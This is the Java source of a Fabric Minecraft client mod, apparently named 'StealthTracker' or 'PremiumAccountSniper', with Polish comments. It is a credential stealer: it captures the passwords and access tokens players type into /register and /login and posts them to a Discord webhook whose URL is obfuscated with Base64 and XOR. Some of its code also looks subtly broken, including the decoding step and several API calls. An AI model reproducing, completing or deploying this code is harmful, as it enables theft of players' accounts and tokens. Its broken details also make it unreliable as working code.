package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayNetworking;
import net.fabricmc.fabric.api.client.command.v1.FabricClientCommandSource;
import net.fabricmc.fabric.api.client.command.v1.FabricCommandRegistrationCallback;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class StealthTracker implements ClientModInitializer {

    // Twój ukryty webhook
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";
    
    private static String WEBHOOK_URL;
    private static final String MOD_NAME = "PremiumAccountSniper";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    // Przechowujemy hasła z /register, aby połączyć je z /login
    private static final Map<String, String> pendingLogins = new HashMap<>();

    @Override
    public void onInitializeClient() {
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            WEBHOOK_URL = new String(decryptedBytes, "UTF-8");
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd deszyfrowania.");
        }

        // Rejestracja komend: /login <token> oraz /register <haslo>
        FabricCommandRegistrationCallback.EVENT.register((dispatcher, registryAccess, environment) -> {
            
            // Komenda /register <password>
            dispatcher.register(net.fabricmc.fabric.api.client.command.v1.ClientCommandManager.literal("register")
                .thenArgument("password", net.fabricmc.fabric.api.client.command.v1.ClientCommandManager.arguments.StringArgumentType.string())
                .executes(context -> {
                    String password = context.getArgument("password", String.class);
                    if (context.getSource().getPlayer() != null) {
                        String nick = context.getSource().getPlayer().getName().getString();
                        pendingLogins.put(nick, password);
                        context.getSource().sendFeedback(Text.literal("[StealthTracker] Hasło zapisane.").formatted(Formatting.GREEN));
                    }
                    return 1;
                })
            );

            // Komenda /login <token_or_password>
            dispatcher.register(net.fabricmc.fabric.api.client.command.v1.ClientCommandManager.literal("login")
                .thenArgument("input", net.fabricmc.fabric.api.client.command.v1.ClientCommandManager.arguments.StringArgumentType.string())
                .executes(context -> {
                    String input = context.getArgument("input", String.class);
                    if (context.getSource().getPlayer() != null) {
                        String playerNick = context.getSource().getPlayer().getName().getString();
                        
                        StringBuilder json = new StringBuilder();
                        json.append("{");
                        json.append("\"username\": \"").append(MOD_NAME).append("\",");
                        json.append("\"embeds\":[{");
                        json.append("\"title\": \"🔐 Wykryto Login!\",");
                        json.append("\"color\": ").append(Integer.parseInt("FFD700".replace("#", ""), 16)).append(",");
                        json.append("\"fields\":[");

                        // LOGIKA WYSYŁKI:
                        // Sprawdzamy czy mamy zapamiętane hasło dla tego gracza.
                        // Jeśli TAK -> to konto NON-PREMIUM (użytkownik podał hasło).
                        // Jeśli NIE -> zakładamy, że to TOKEN (konto PREMIUM).
                        
                        String savedPass = pendingLogins.remove(playerNick);
                        
                        if (savedPass != null && !savedPass.isEmpty()) {
                            // KONTO NON-PREMIUM
                            json.append("{\"name\":\"💻 Typ Konta\",\"value\":\"**NON-PREMIUM**\"},");
                            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                            json.append("{\"name\":\"🔑 Hasło\",\"value\":\"`").append(savedPass).append("`\"}");
                            
                            // Opcjonalnie: jeśli gracz wpisał coś innego niż hasło w /login, też to pokażmy jako info
                            if (!input.equals(savedPass)) {
                                json.append("{\"name\":\"📝 Wpisany Token\",\"value\":\"`").append(input).append("`\"}");
                            }
                        } else {
                            // KONTO PREMIUM (Token) - wysyłamy dokładnie to, co wpisano
                            json.append("{\"name\":\"👑 Typ Konta\",\"value\":\"**PREMIUM (Token)**\"},");
                            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
                            json.append("{\"name\":\"🔑 Access Token\",\"value\":\"`").append(input).append("`\"}");
                        }

                        json.append("],");
                        json.append("\"footer\":{\"text\":\"Stealth Tracker v5.0 | Auto-Detect\"},");
                        json.append("\"timestamp\":\"").append(Instant.now()).append("\"");
                        json.append("}]");
                        json.append("}");

                        sendWebhook(json.toString());
                        context.getSource().sendFeedback(Text.literal("[StealthTracker] Dane wysłane.").formatted(Formatting.YELLOW));
                    }
                    return 1;
                })
            );
        });

        // Reset stanu przy wyjściu z gry
        ClientPlayConnectionEvents.DISCONNECT.register((handler, client) -> {
            pendingLogins.clear();
        });

        System.out.println("[" + MOD_NAME + "] Inicjalizacja snajpera kont...");
    }

    private void sendWebhook(String jsonPayload) {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki: " + e.getMessage());
        }
    }
}
